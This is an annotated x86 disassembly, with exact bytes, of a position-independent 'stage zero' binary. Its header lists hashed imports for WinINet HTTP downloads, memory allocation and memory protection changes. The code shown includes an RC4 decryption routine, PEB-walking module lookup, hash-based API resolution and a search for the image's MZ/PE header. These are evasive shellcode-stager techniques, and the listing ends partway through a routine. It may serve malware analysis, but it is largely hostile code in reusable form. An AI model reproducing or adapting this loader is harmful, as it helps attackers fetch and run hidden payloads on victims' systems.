; reference disassembly of 31_stage_zero_wait_x86.bin (x86, 10224 bytes)
;==============================================================================
; entry point: 0x00000000
; API resolver: 0x410; module lookup: 0x530; name hash: 0x8c0
; wait logic: hash load 0x1255, call 0x1e4a: WaitForSingleObject((HANDLE)-1, 0) [stack args -1, 0, 0] (non-blocking wait variant)
; code range: 0x0000..0x27e0; trailing data: 0x27e0..0x27f0 (16 bytes)
; sha256: fe94018d680fbf56b635177815b88627d8cd896d998c284547c23d664d55cf3c
; API hashes observed in this module:
;   0x45fdbaf4  RtlExitUserThread
;   0x7bd7a4ab  WaitForSingleObject
;   0xdf411511  NtAllocateVirtualMemory
;   0xd811ed97  RtlAllocateHeap
;   0xcf5cd418  RtlReAllocateHeap
;   0x96846bc1  LoadLibraryA
;   0x3a8271c1  InternetOpenA
;   0x4d4b1176  InternetConnectA
;   0x815d4594  HttpOpenRequestA
;   0x4e850e9d  InternetSetOptionA
;   0xf4bfe200  HttpAddRequestHeadersA
;   0xec855045  HttpSendRequestA
;   0xf756e153  InternetQueryDataAvailable
;   0x00b95b24  InternetReadFile
;   0xce9b0ac8  InternetCloseHandle
;   0x62cfe28a  CryptStringToBinaryA
;   0x0fd2d2a7  CryptBinaryToStringA
;   0x7cd38ecb  RtlFreeHeap
;   0x5a6ec33a  sprintf
;   0xce1f3910  NtProtectVirtualMemory
;   0x451b6c4c  LdrGetDllHandleEx
;   0x12e6f825  LdrGetProcedureAddress
;   0xfe6e3d5a  [module] kernel32.dll
;==============================================================================
; --- entry point (position independent) ---
00000000: 52                         push edx
00000001: 51                         push ecx
00000002: e8 69 1e 00 00             call 0x1e70
00000007: 8b 44 24 1c                mov eax, dword ptr [esp + 0x1c]
0000000b: e8 1b 00 00 00             call 0x2b
00000010: c3                         ret
00000011: 8b 44 24 18                mov eax, dword ptr [esp + 0x18]
00000015: e8 0b 00 00 00             call 0x25
0000001a: c3                         ret
0000001b: 8b 44 24 18                mov eax, dword ptr [esp + 0x18]
0000001f: e8 01 00 00 00             call 0x25
00000024: c3                         ret
00000025: 89 e2                      mov edx, esp
00000027: ff 64 24 20                jmp dword ptr [esp + 0x20]
0000002b: 89 e2                      mov edx, esp
0000002d: ff 64 24 24                jmp dword ptr [esp + 0x24]
00000031: 66 90                      nop   ; GAS-encoding override (exact bytes)
00000033: 90                         nop
00000034: 66 90                      nop   ; GAS-encoding override (exact bytes)
00000036: 66 90                      nop   ; GAS-encoding override (exact bytes)
00000038: 66 90                      nop   ; GAS-encoding override (exact bytes)
0000003a: 66 90                      nop   ; GAS-encoding override (exact bytes)
0000003c: 66 90                      nop   ; GAS-encoding override (exact bytes)
0000003e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00000040: 55                         push ebp
00000041: 31 c0                      xor eax, eax
00000043: 57                         push edi
00000044: 56                         push esi
00000045: 53                         push ebx
00000046: 81 ec 10 01 00 00          sub esp, 0x110
0000004c: 8b ac 24 30 01 00 00       mov ebp, dword ptr [esp + 0x130]
00000053: 8d 74 24 10                lea esi, [esp + 0x10]
00000057: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
0000005e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00000060: 88 04 06                   mov byte ptr [esi + eax], al
00000063: 83 c0 01                   add eax, 1
00000066: 3d 00 01 00 00             cmp eax, 0x100
0000006b: 75 f3                      jne 0x60
0000006d: 31 db                      xor ebx, ebx
0000006f: 31 c9                      xor ecx, ecx
00000071: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000078: 89 c8                      mov eax, ecx
0000007a: 0f b6 3c 0e                movzx edi, byte ptr [esi + ecx]
0000007e: 99                         cdq
0000007f: f7 bc 24 34 01 00 00       idiv dword ptr [esp + 0x134]
00000086: 89 f8                      mov eax, edi
00000088: 02 44 15 00                add al, byte ptr [ebp + edx]
0000008c: 01 c3                      add ebx, eax
0000008e: 0f b6 db                   movzx ebx, bl
00000091: 8d 04 1e                   lea eax, [esi + ebx]
00000094: 0f b6 10                   movzx edx, byte ptr [eax]
00000097: 88 14 0e                   mov byte ptr [esi + ecx], dl
0000009a: 89 fa                      mov edx, edi
0000009c: 83 c1 01                   add ecx, 1
0000009f: 88 10                      mov byte ptr [eax], dl
000000a1: 81 f9 00 01 00 00          cmp ecx, 0x100
000000a7: 75 cf                      jne 0x78
000000a9: 8b 84 24 2c 01 00 00       mov eax, dword ptr [esp + 0x12c]
000000b0: 89 34 24                   mov dword ptr [esp], esi
000000b3: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
000000b7: 8b 84 24 24 01 00 00       mov eax, dword ptr [esp + 0x124]
000000be: 89 44 24 08                mov dword ptr [esp + 8], eax
000000c2: 8b 84 24 28 01 00 00       mov eax, dword ptr [esp + 0x128]
000000c9: 89 44 24 04                mov dword ptr [esp + 4], eax
000000cd: e8 0e 00 00 00             call 0xe0
000000d2: 81 c4 10 01 00 00          add esp, 0x110
000000d8: 5b                         pop ebx
000000d9: 5e                         pop esi
000000da: 5f                         pop edi
000000db: 5d                         pop ebp
000000dc: c3                         ret
000000dd: 90                         nop
000000de: 90                         nop
000000df: 90                         nop
000000e0: 55                         push ebp
000000e1: 57                         push edi
000000e2: 56                         push esi
000000e3: 53                         push ebx
000000e4: 83 ec 04                   sub esp, 4
000000e7: 8b 44 24 24                mov eax, dword ptr [esp + 0x24]
000000eb: 8b 7c 24 18                mov edi, dword ptr [esp + 0x18]
000000ef: 85 c0                      test eax, eax
000000f1: 74 51                      je 0x144
000000f3: 31 c9                      xor ecx, ecx
000000f5: 31 db                      xor ebx, ebx
000000f7: 31 d2                      xor edx, edx
000000f9: 89 0c 24                   mov dword ptr [esp], ecx
000000fc: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000100: 83 c3 01                   add ebx, 1
00000103: 0f b6 0c 24                movzx ecx, byte ptr [esp]
00000107: 0f b6 db                   movzx ebx, bl
0000010a: 8d 34 1f                   lea esi, [edi + ebx]
0000010d: 0f b6 06                   movzx eax, byte ptr [esi]
00000110: 01 c1                      add ecx, eax
00000112: 0f b6 c9                   movzx ecx, cl
00000115: 8d 2c 0f                   lea ebp, [edi + ecx]
00000118: 89 0c 24                   mov dword ptr [esp], ecx
0000011b: 0f b6 4d 00                movzx ecx, byte ptr [ebp]
0000011f: 88 0e                      mov byte ptr [esi], cl
00000121: 8b 4c 24 1c                mov ecx, dword ptr [esp + 0x1c]
00000125: 88 45 00                   mov byte ptr [ebp], al
00000128: 02 06                      add al, byte ptr [esi]
0000012a: 8b 74 24 20                mov esi, dword ptr [esp + 0x20]
0000012e: 0f b6 c0                   movzx eax, al
00000131: 0f b6 04 07                movzx eax, byte ptr [edi + eax]
00000135: 32 04 16                   xor al, byte ptr [esi + edx]
00000138: 88 04 11                   mov byte ptr [ecx + edx], al
0000013b: 83 c2 01                   add edx, 1
0000013e: 3b 54 24 24                cmp edx, dword ptr [esp + 0x24]
00000142: 75 bc                      jne 0x100
00000144: 83 c4 04                   add esp, 4
00000147: 5b                         pop ebx
00000148: 5e                         pop esi
00000149: 5f                         pop edi
0000014a: 5d                         pop ebp
0000014b: c3                         ret
0000014c: 90                         nop
0000014d: 90                         nop
0000014e: 90                         nop
0000014f: 90                         nop
00000150: 55                         push ebp
00000151: 31 c9                      xor ecx, ecx
00000153: 57                         push edi
00000154: 56                         push esi
00000155: 53                         push ebx
00000156: 8b 74 24 14                mov esi, dword ptr [esp + 0x14]
0000015a: 31 db                      xor ebx, ebx
0000015c: 8b 6c 24 18                mov ebp, dword ptr [esp + 0x18]
00000160: 89 c8                      mov eax, ecx
00000162: 0f b6 3c 0e                movzx edi, byte ptr [esi + ecx]
00000166: 99                         cdq
00000167: f7 7c 24 1c                idiv dword ptr [esp + 0x1c]
0000016b: 89 f8                      mov eax, edi
0000016d: 02 44 15 00                add al, byte ptr [ebp + edx]
00000171: 01 c3                      add ebx, eax
00000173: 0f b6 db                   movzx ebx, bl
00000176: 8d 04 1e                   lea eax, [esi + ebx]
00000179: 0f b6 10                   movzx edx, byte ptr [eax]
0000017c: 88 14 0e                   mov byte ptr [esi + ecx], dl
0000017f: 89 fa                      mov edx, edi
00000181: 83 c1 01                   add ecx, 1
00000184: 88 10                      mov byte ptr [eax], dl
00000186: 81 f9 00 01 00 00          cmp ecx, 0x100
0000018c: 75 d2                      jne 0x160
0000018e: 5b                         pop ebx
0000018f: 5e                         pop esi
00000190: 5f                         pop edi
00000191: 5d                         pop ebp
00000192: c3                         ret
00000193: 90                         nop
00000194: 90                         nop
00000195: 90                         nop
00000196: 90                         nop
00000197: 90                         nop
00000198: 90                         nop
00000199: 90                         nop
0000019a: 90                         nop
0000019b: 90                         nop
0000019c: 90                         nop
0000019d: 90                         nop
0000019e: 90                         nop
0000019f: 90                         nop
000001a0: 55                         push ebp
000001a1: 57                         push edi
000001a2: 56                         push esi
000001a3: 53                         push ebx
000001a4: 83 ec 2c                   sub esp, 0x2c
000001a7: 0f b6 44 24 50             movzx eax, byte ptr [esp + 0x50]
000001ac: 8b 5c 24 44                mov ebx, dword ptr [esp + 0x44]
000001b0: 8b 7c 24 48                mov edi, dword ptr [esp + 0x48]
000001b4: 8b 74 24 4c                mov esi, dword ptr [esp + 0x4c]
000001b8: 88 44 24 1b                mov byte ptr [esp + 0x1b], al
000001bc: 39 33                      cmp dword ptr [ebx], esi
000001be: 0f 87 cc 00 00 00          ja 0x290
000001c4: 8d 56 01                   lea edx, [esi + 1]
000001c7: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
000001cd: 89 54 24 08                mov dword ptr [esp + 8], edx
000001d1: 8b 54 24 40                mov edx, dword ptr [esp + 0x40]
000001d5: c7 44 24 04 08 00 00 00    mov dword ptr [esp + 4], 8
000001dd: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
000001e0: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
000001e3: 89 04 24                   mov dword ptr [esp], eax
000001e6: ff 92 90 00 00 00          call dword ptr [edx + 0x90]
000001ec: 89 c1                      mov ecx, eax
000001ee: 8b 03                      mov eax, dword ptr [ebx]
000001f0: 83 ec 0c                   sub esp, 0xc
000001f3: 39 c6                      cmp esi, eax
000001f5: 76 33                      jbe 0x22a
000001f7: 89 4c 24 1c                mov dword ptr [esp + 0x1c], ecx
000001fb: 89 cd                      mov ebp, ecx
000001fd: 0f b6 4c 24 1b             movzx ecx, byte ptr [esp + 0x1b]
00000202: eb 15                      jmp 0x219
00000204: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000208: 88 55 00                   mov byte ptr [ebp], dl
0000020b: 8b 03                      mov eax, dword ptr [ebx]
0000020d: 83 c5 01                   add ebp, 1
00000210: 83 c0 01                   add eax, 1
00000213: 89 03                      mov dword ptr [ebx], eax
00000215: 39 f0                      cmp eax, esi
00000217: 73 67                      jae 0x280
00000219: 0f b6 14 07                movzx edx, byte ptr [edi + eax]
0000021d: 38 ca                      cmp dl, cl
0000021f: 75 e7                      jne 0x208
00000221: 83 c0 01                   add eax, 1
00000224: 8b 4c 24 1c                mov ecx, dword ptr [esp + 0x1c]
00000228: 89 03                      mov dword ptr [ebx], eax
0000022a: 85 c9                      test ecx, ecx
0000022c: 74 1a                      je 0x248
0000022e: 89 c8                      mov eax, ecx
00000230: e8 1b 23 00 00             call 0x2550
00000235: 85 c0                      test eax, eax
00000237: 74 0f                      je 0x248
00000239: 83 c4 2c                   add esp, 0x2c
0000023c: 89 c8                      mov eax, ecx
0000023e: 5b                         pop ebx
0000023f: 5e                         pop esi
00000240: 5f                         pop edi
00000241: 5d                         pop ebp
00000242: c3                         ret
00000243: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000247: 90                         nop
00000248: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
0000024e: 89 4c 24 08                mov dword ptr [esp + 8], ecx
00000252: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
0000025a: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
0000025d: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00000260: 89 04 24                   mov dword ptr [esp], eax
00000263: 8b 44 24 40                mov eax, dword ptr [esp + 0x40]
00000267: ff 90 98 00 00 00          call dword ptr [eax + 0x98]
0000026d: 31 c9                      xor ecx, ecx
0000026f: 83 ec 0c                   sub esp, 0xc
00000272: 89 c8                      mov eax, ecx
00000274: 83 c4 2c                   add esp, 0x2c
00000277: 5b                         pop ebx
00000278: 5e                         pop esi
00000279: 5f                         pop edi
0000027a: 5d                         pop ebp
0000027b: c3                         ret
0000027c: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000280: 8b 4c 24 1c                mov ecx, dword ptr [esp + 0x1c]
00000284: eb a4                      jmp 0x22a
00000286: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
0000028d: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000290: 83 c4 2c                   add esp, 0x2c
00000293: 31 c9                      xor ecx, ecx
00000295: 5b                         pop ebx
00000296: 89 c8                      mov eax, ecx
00000298: 5e                         pop esi
00000299: 5f                         pop edi
0000029a: 5d                         pop ebp
0000029b: c3                         ret
0000029c: 90                         nop
0000029d: 90                         nop
0000029e: 90                         nop
0000029f: 90                         nop
000002a0: 8b 44 24 04                mov eax, dword ptr [esp + 4]
000002a4: 8d 50 e0                   lea edx, [eax - 0x20]
000002a7: 3c 60                      cmp al, 0x60
000002a9: 0f 47 c2                   cmova eax, edx
000002ac: c3                         ret
000002ad: 90                         nop
000002ae: 90                         nop
000002af: 90                         nop
000002b0: 55                         push ebp
000002b1: 31 ed                      xor ebp, ebp
000002b3: 57                         push edi
000002b4: 56                         push esi
000002b5: 53                         push ebx
000002b6: 83 ec 1c                   sub esp, 0x1c
000002b9: 8b 5c 24 38                mov ebx, dword ptr [esp + 0x38]
000002bd: 89 1c 24                   mov dword ptr [esp], ebx
000002c0: e8 6b 22 00 00             call 0x2530
000002c5: 8b 54 24 30                mov edx, dword ptr [esp + 0x30]
000002c9: 89 c6                      mov esi, eax
000002cb: 85 d2                      test edx, edx
000002cd: 74 0e                      je 0x2dd
000002cf: 8b 44 24 30                mov eax, dword ptr [esp + 0x30]
000002d3: 89 04 24                   mov dword ptr [esp], eax
000002d6: e8 55 22 00 00             call 0x2530
000002db: 89 c5                      mov ebp, eax
000002dd: 8b 44 24 34                mov eax, dword ptr [esp + 0x34]
000002e1: 85 c0                      test eax, eax
000002e3: 0f 84 87 00 00 00          je 0x370
000002e9: 8b 44 24 34                mov eax, dword ptr [esp + 0x34]
000002ed: 89 04 24                   mov dword ptr [esp], eax
000002f0: e8 3b 22 00 00             call 0x2530
000002f5: 89 c7                      mov edi, eax
000002f7: 8d 44 05 00                lea eax, [ebp + eax]
000002fb: 39 c6                      cmp esi, eax
000002fd: 0f 8c 8d 00 00 00          jl 0x390
00000303: 85 ed                      test ebp, ebp
00000305: 0f 9f c2                   setg dl
00000308: 85 ff                      test edi, edi
0000030a: 0f 9f c0                   setg al
0000030d: 84 d2                      test dl, dl
0000030f: 0f 84 9b 00 00 00          je 0x3b0
00000315: 84 c0                      test al, al
00000317: 0f 84 93 00 00 00          je 0x3b0
0000031d: 39 f5                      cmp ebp, esi
0000031f: 7f 6f                      jg 0x390
00000321: 8b 44 24 30                mov eax, dword ptr [esp + 0x30]
00000325: 89 1c 24                   mov dword ptr [esp], ebx
00000328: 89 44 24 04                mov dword ptr [esp + 4], eax
0000032c: e8 4f 22 00 00             call 0x2580
00000331: 85 c0                      test eax, eax
00000333: 74 5b                      je 0x390
00000335: 8b 44 24 34                mov eax, dword ptr [esp + 0x34]
00000339: 89 1c 24                   mov dword ptr [esp], ebx
0000033c: 89 44 24 04                mov dword ptr [esp + 4], eax
00000340: e8 3b 22 00 00             call 0x2580
00000345: 85 c0                      test eax, eax
00000347: 74 47                      je 0x390
00000349: 8b 44 24 30                mov eax, dword ptr [esp + 0x30]
0000034d: 89 04 24                   mov dword ptr [esp], eax
00000350: e8 db 21 00 00             call 0x2530
00000355: 01 c3                      add ebx, eax
00000357: 74 37                      je 0x390
00000359: 89 1c 24                   mov dword ptr [esp], ebx
0000035c: e8 cf 21 00 00             call 0x2530
00000361: 39 c7                      cmp edi, eax
00000363: 7f 2b                      jg 0x390
00000365: 29 f8                      sub eax, edi
00000367: 74 27                      je 0x390
00000369: c6 04 03 00                mov byte ptr [ebx + eax], 0
0000036d: eb 23                      jmp 0x392
0000036f: 90                         nop
00000370: 39 f5                      cmp ebp, esi
00000372: 7f 1c                      jg 0x390
00000374: 85 ed                      test ebp, ebp
00000376: 7e 18                      jle 0x390
00000378: 8b 44 24 30                mov eax, dword ptr [esp + 0x30]
0000037c: 89 1c 24                   mov dword ptr [esp], ebx
0000037f: 89 44 24 04                mov dword ptr [esp + 4], eax
00000383: e8 f8 21 00 00             call 0x2580
00000388: 85 c0                      test eax, eax
0000038a: 75 14                      jne 0x3a0
0000038c: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000390: 31 db                      xor ebx, ebx
00000392: 83 c4 1c                   add esp, 0x1c
00000395: 89 d8                      mov eax, ebx
00000397: 5b                         pop ebx
00000398: 5e                         pop esi
00000399: 5f                         pop edi
0000039a: 5d                         pop ebp
0000039b: c3                         ret
0000039c: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
000003a0: 8b 44 24 30                mov eax, dword ptr [esp + 0x30]
000003a4: 89 04 24                   mov dword ptr [esp], eax
000003a7: e8 84 21 00 00             call 0x2530
000003ac: 01 c3                      add ebx, eax
000003ae: eb e2                      jmp 0x392
000003b0: 39 f5                      cmp ebp, esi
000003b2: 7f 04                      jg 0x3b8
000003b4: 84 d2                      test dl, dl
000003b6: 75 c0                      jne 0x378
000003b8: 39 fe                      cmp esi, edi
000003ba: 7c d4                      jl 0x390
000003bc: 84 c0                      test al, al
000003be: 74 d0                      je 0x390
000003c0: 8b 44 24 34                mov eax, dword ptr [esp + 0x34]
000003c4: 89 1c 24                   mov dword ptr [esp], ebx
000003c7: 89 44 24 04                mov dword ptr [esp + 4], eax
000003cb: e8 b0 21 00 00             call 0x2580
000003d0: 85 c0                      test eax, eax
000003d2: 74 bc                      je 0x390
000003d4: 29 fe                      sub esi, edi
000003d6: 74 b8                      je 0x390
000003d8: c6 04 33 00                mov byte ptr [ebx + esi], 0
000003dc: eb b4                      jmp 0x392
000003de: 90                         nop
000003df: 90                         nop
000003e0: 8b 54 24 04                mov edx, dword ptr [esp + 4]
000003e4: 89 d0                      mov eax, edx
000003e6: 83 f0 09                   xor eax, 9
000003e9: 01 c2                      add edx, eax
000003eb: 89 d0                      mov eax, edx
000003ed: c1 e0 0d                   shl eax, 0xd
000003f0: 31 d0                      xor eax, edx
000003f2: 89 c2                      mov edx, eax
000003f4: c1 ea 13                   shr edx, 0x13
000003f7: 01 d0                      add eax, edx
000003f9: c3                         ret
000003fa: 90                         nop
000003fb: 90                         nop
000003fc: 90                         nop
000003fd: 90                         nop
000003fe: 90                         nop
000003ff: 90                         nop
00000400: e9 db ff ff ff             jmp 0x3e0   ; GAS-encoding override (exact bytes)
00000405: 90                         nop
00000406: 90                         nop
00000407: 90                         nop
00000408: 90                         nop
00000409: 90                         nop
0000040a: 90                         nop
0000040b: 90                         nop
0000040c: 90                         nop
0000040d: 90                         nop
0000040e: 90                         nop
0000040f: 90                         nop
; --- API export resolver (PEB export directory walk, custom name hash) ---
00000410: 55                         push ebp
00000411: 57                         push edi
00000412: 56                         push esi
00000413: 53                         push ebx
00000414: 83 ec 3c                   sub esp, 0x3c
00000417: 8b 4c 24 58                mov ecx, dword ptr [esp + 0x58]
0000041b: 8b 41 3c                   mov eax, dword ptr [ecx + 0x3c]
0000041e: 01 c8                      add eax, ecx
00000420: 8b 78 78                   mov edi, dword ptr [eax + 0x78]
00000423: 89 44 24 1c                mov dword ptr [esp + 0x1c], eax
00000427: 01 cf                      add edi, ecx
00000429: 8b 47 24                   mov eax, dword ptr [edi + 0x24]
0000042c: 8b 5f 20                   mov ebx, dword ptr [edi + 0x20]
0000042f: 89 44 24 14                mov dword ptr [esp + 0x14], eax
00000433: 8b 47 1c                   mov eax, dword ptr [edi + 0x1c]
00000436: 01 cb                      add ebx, ecx
00000438: 89 44 24 18                mov dword ptr [esp + 0x18], eax
0000043c: 8b 47 18                   mov eax, dword ptr [edi + 0x18]
0000043f: 85 c0                      test eax, eax
00000441: 74 6d                      je 0x4b0
00000443: 31 f6                      xor esi, esi
00000445: 89 f5                      mov ebp, esi
00000447: 89 fe                      mov esi, edi
00000449: eb 10                      jmp 0x45b
0000044b: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
0000044f: 90                         nop
00000450: 83 c5 01                   add ebp, 1
00000453: 83 c3 04                   add ebx, 4
00000456: 39 6e 18                   cmp dword ptr [esi + 0x18], ebp
00000459: 76 55                      jbe 0x4b0
0000045b: 8b 7c 24 58                mov edi, dword ptr [esp + 0x58]
0000045f: 03 3b                      add edi, dword ptr [ebx]
00000461: 89 3c 24                   mov dword ptr [esp], edi
00000464: e8 57 04 00 00             call 0x8c0
00000469: 3b 44 24 54                cmp eax, dword ptr [esp + 0x54]
0000046d: 75 e1                      jne 0x450
0000046f: 8b 44 24 14                mov eax, dword ptr [esp + 0x14]
00000473: 8b 54 24 58                mov edx, dword ptr [esp + 0x58]
00000477: 89 ee                      mov esi, ebp
00000479: 8b 4c 24 1c                mov ecx, dword ptr [esp + 0x1c]
0000047d: 8d 04 70                   lea eax, [eax + esi*2]
00000480: 0f b7 04 10                movzx eax, word ptr [eax + edx]
00000484: 8b 54 24 18                mov edx, dword ptr [esp + 0x18]
00000488: 8d 04 82                   lea eax, [edx + eax*4]
0000048b: 8b 54 24 58                mov edx, dword ptr [esp + 0x58]
0000048f: 8b 04 10                   mov eax, dword ptr [eax + edx]
00000492: 8b 51 78                   mov edx, dword ptr [ecx + 0x78]
00000495: 39 d0                      cmp eax, edx
00000497: 76 07                      jbe 0x4a0
00000499: 03 51 7c                   add edx, dword ptr [ecx + 0x7c]
0000049c: 39 d0                      cmp eax, edx
0000049e: 72 20                      jb 0x4c0
000004a0: 03 44 24 58                add eax, dword ptr [esp + 0x58]
000004a4: 83 c4 3c                   add esp, 0x3c
000004a7: 5b                         pop ebx
000004a8: 5e                         pop esi
000004a9: 5f                         pop edi
000004aa: 5d                         pop ebp
000004ab: c3                         ret
000004ac: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
000004b0: 83 c4 3c                   add esp, 0x3c
000004b3: 31 c0                      xor eax, eax
000004b5: 5b                         pop ebx
000004b6: 5e                         pop esi
000004b7: 5f                         pop edi
000004b8: 5d                         pop ebp
000004b9: c3                         ret
000004ba: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
000004c0: 89 3c 24                   mov dword ptr [esp], edi
000004c3: 89 7c 24 2c                mov dword ptr [esp + 0x2c], edi
000004c7: c7 44 24 24 00 00 00 00    mov dword ptr [esp + 0x24], 0
000004cf: c7 44 24 28 00 00 00 00    mov dword ptr [esp + 0x28], 0
000004d7: e8 54 20 00 00             call 0x2530
000004dc: 89 3c 24                   mov dword ptr [esp], edi
000004df: 66 89 44 24 28             mov word ptr [esp + 0x28], ax
000004e4: e8 47 20 00 00             call 0x2530
000004e9: c7 44 24 08 00 00 00 00    mov dword ptr [esp + 8], 0
000004f1: 83 c0 01                   add eax, 1
000004f4: 66 89 44 24 2a             mov word ptr [esp + 0x2a], ax
000004f9: 8d 44 24 24                lea eax, [esp + 0x24]
000004fd: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
00000501: 8d 44 24 28                lea eax, [esp + 0x28]
00000505: 89 44 24 04                mov dword ptr [esp + 4], eax
00000509: 8b 44 24 58                mov eax, dword ptr [esp + 0x58]
0000050d: 89 04 24                   mov dword ptr [esp], eax
00000510: 8b 44 24 50                mov eax, dword ptr [esp + 0x50]
00000514: ff 90 a4 00 00 00          call dword ptr [eax + 0xa4]
0000051a: 83 ec 10                   sub esp, 0x10
0000051d: 8b 44 24 24                mov eax, dword ptr [esp + 0x24]
00000521: 83 c4 3c                   add esp, 0x3c
00000524: 5b                         pop ebx
00000525: 5e                         pop esi
00000526: 5f                         pop edi
00000527: 5d                         pop ebp
00000528: c3                         ret
00000529: 90                         nop
0000052a: 90                         nop
0000052b: 90                         nop
0000052c: 90                         nop
0000052d: 90                         nop
0000052e: 90                         nop
0000052f: 90                         nop
; --- PEB module lookup by uppercase UTF-16LE module-name hash ---
00000530: 55                         push ebp
00000531: 57                         push edi
00000532: 56                         push esi
00000533: 53                         push ebx
00000534: 81 ec 8c 00 00 00          sub esp, 0x8c
0000053a: 64 a1 30 00 00 00          mov eax, dword ptr fs:[0x30]
00000540: 8b 40 0c                   mov eax, dword ptr [eax + 0xc]
00000543: 8b 9c 24 a4 00 00 00       mov ebx, dword ptr [esp + 0xa4]
0000054a: 8b 70 0c                   mov esi, dword ptr [eax + 0xc]
0000054d: 85 f6                      test esi, esi
0000054f: 75 25                      jne 0x576
00000551: e9 9a 00 00 00             jmp 0x5f0
00000556: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
0000055d: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000560: 89 14 24                   mov dword ptr [esp], edx
00000563: e8 b8 03 00 00             call 0x920
00000568: 39 d8                      cmp eax, ebx
0000056a: 0f 84 8d 00 00 00          je 0x5fd
00000570: 8b 36                      mov esi, dword ptr [esi]
00000572: 85 f6                      test esi, esi
00000574: 74 7a                      je 0x5f0
00000576: 8b 56 18                   mov edx, dword ptr [esi + 0x18]
00000579: 85 d2                      test edx, edx
0000057b: 74 73                      je 0x5f0
0000057d: 8b 56 30                   mov edx, dword ptr [esi + 0x30]
00000580: 85 d2                      test edx, edx
00000582: 74 6c                      je 0x5f0
00000584: 85 db                      test ebx, ebx
00000586: 75 d8                      jne 0x560
00000588: 0f b7 6e 2c                movzx ebp, word ptr [esi + 0x2c]
0000058c: 8d 7c 24 20                lea edi, [esp + 0x20]
00000590: b9 18 00 00 00             mov ecx, 0x18
00000595: 89 d8                      mov eax, ebx
00000597: f3 ab                      rep stosd dword ptr es:[edi], eax
00000599: c7 44 24 1c 00 00 00 00    mov dword ptr [esp + 0x1c], 0
000005a1: 85 ed                      test ebp, ebp
000005a3: 74 20                      je 0x5c5
000005a5: 31 ff                      xor edi, edi
000005a7: 31 c0                      xor eax, eax
000005a9: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
000005b0: 0f b6 0c 0a                movzx ecx, byte ptr [edx + ecx]
000005b4: 83 c7 01                   add edi, 1
000005b7: 88 4c 04 1c                mov byte ptr [esp + eax + 0x1c], cl
000005bb: 0f b7 c7                   movzx eax, di
000005be: 8d 0c 00                   lea ecx, [eax + eax]
000005c1: 39 e9                      cmp ecx, ebp
000005c3: 7c eb                      jl 0x5b0
000005c5: 8d 44 24 1c                lea eax, [esp + 0x1c]
000005c9: 89 44 24 04                mov dword ptr [esp + 4], eax
000005cd: 8b 84 24 a0 00 00 00       mov eax, dword ptr [esp + 0xa0]
000005d4: 89 04 24                   mov dword ptr [esp], eax
000005d7: e8 c4 00 00 00             call 0x6a0
000005dc: 85 c0                      test eax, eax
000005de: 74 90                      je 0x570
000005e0: 8b 46 18                   mov eax, dword ptr [esi + 0x18]
000005e3: 81 c4 8c 00 00 00          add esp, 0x8c
000005e9: 5b                         pop ebx
000005ea: 5e                         pop esi
000005eb: 5f                         pop edi
000005ec: 5d                         pop ebp
000005ed: c3                         ret
000005ee: 66 90                      nop   ; GAS-encoding override (exact bytes)
000005f0: 31 c0                      xor eax, eax
000005f2: 81 c4 8c 00 00 00          add esp, 0x8c
000005f8: 5b                         pop ebx
000005f9: 5e                         pop esi
000005fa: 5f                         pop edi
000005fb: 5d                         pop ebp
000005fc: c3                         ret
000005fd: 8b 84 24 a8 00 00 00       mov eax, dword ptr [esp + 0xa8]
00000604: 85 c0                      test eax, eax
00000606: 74 d8                      je 0x5e0
00000608: 8b 46 28                   mov eax, dword ptr [esi + 0x28]
0000060b: eb e5                      jmp 0x5f2
0000060d: 90                         nop
0000060e: 90                         nop
0000060f: 90                         nop
00000610: 64 a1 30 00 00 00          mov eax, dword ptr fs:[0x30]
00000616: 8b 40 0c                   mov eax, dword ptr [eax + 0xc]
00000619: eb 08                      jmp 0x623
0000061b: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
0000061f: 90                         nop
00000620: 83 e8 01                   sub eax, 1
00000623: 66 81 38 4d 5a             cmp word ptr [eax], 0x5a4d   ; literal "MZ"
00000628: 75 f6                      jne 0x620
0000062a: 8b 50 3c                   mov edx, dword ptr [eax + 0x3c]
0000062d: 8d 4a c0                   lea ecx, [edx - 0x40]
00000630: 81 f9 bf 03 00 00          cmp ecx, 0x3bf
00000636: 77 e8                      ja 0x620
00000638: 81 3c 10 50 45 00 00       cmp dword ptr [eax + edx], 0x4550
0000063f: 75 df                      jne 0x620
00000641: c3                         ret
00000642: 90                         nop
00000643: 90                         nop
00000644: 90                         nop
00000645: 90                         nop
00000646: 90                         nop
00000647: 90                         nop
00000648: 90                         nop
00000649: 90                         nop
0000064a: 90                         nop
0000064b: 90                         nop
0000064c: 90                         nop
0000064d: 90                         nop
0000064e: 90                         nop
0000064f: 90                         nop
00000650: 8b 44 24 04                mov eax, dword ptr [esp + 4]
00000654: 8d 50 14                   lea edx, [eax + 0x14]
